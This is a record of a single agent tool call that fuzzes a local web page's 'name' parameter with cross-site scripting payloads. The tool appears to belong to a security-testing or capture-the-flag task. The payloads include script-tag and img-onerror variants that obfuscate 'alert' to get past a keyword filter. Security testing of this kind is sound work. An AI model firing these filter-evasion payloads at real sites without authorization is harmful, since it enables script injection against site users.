# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-body-size":4096,"query":{"name":"{{params(p)}}"},"timeout":15,"url":"http://127.0.0.1:32920/page","variables":{"p":["\u003cb\u003ebold\u003c/b\u003e","\u003cscript\u003ewindow['al'+'ert']('XSS')\u003c/script\u003e","\u003cscript\u003eal\\u0065rt('XSS')\u003c/script\u003e","\u003cimg src=x onerror=window['al'+'ert']('XSS')\u003e"]}},"identifier":"test_alert_bypass"}
```

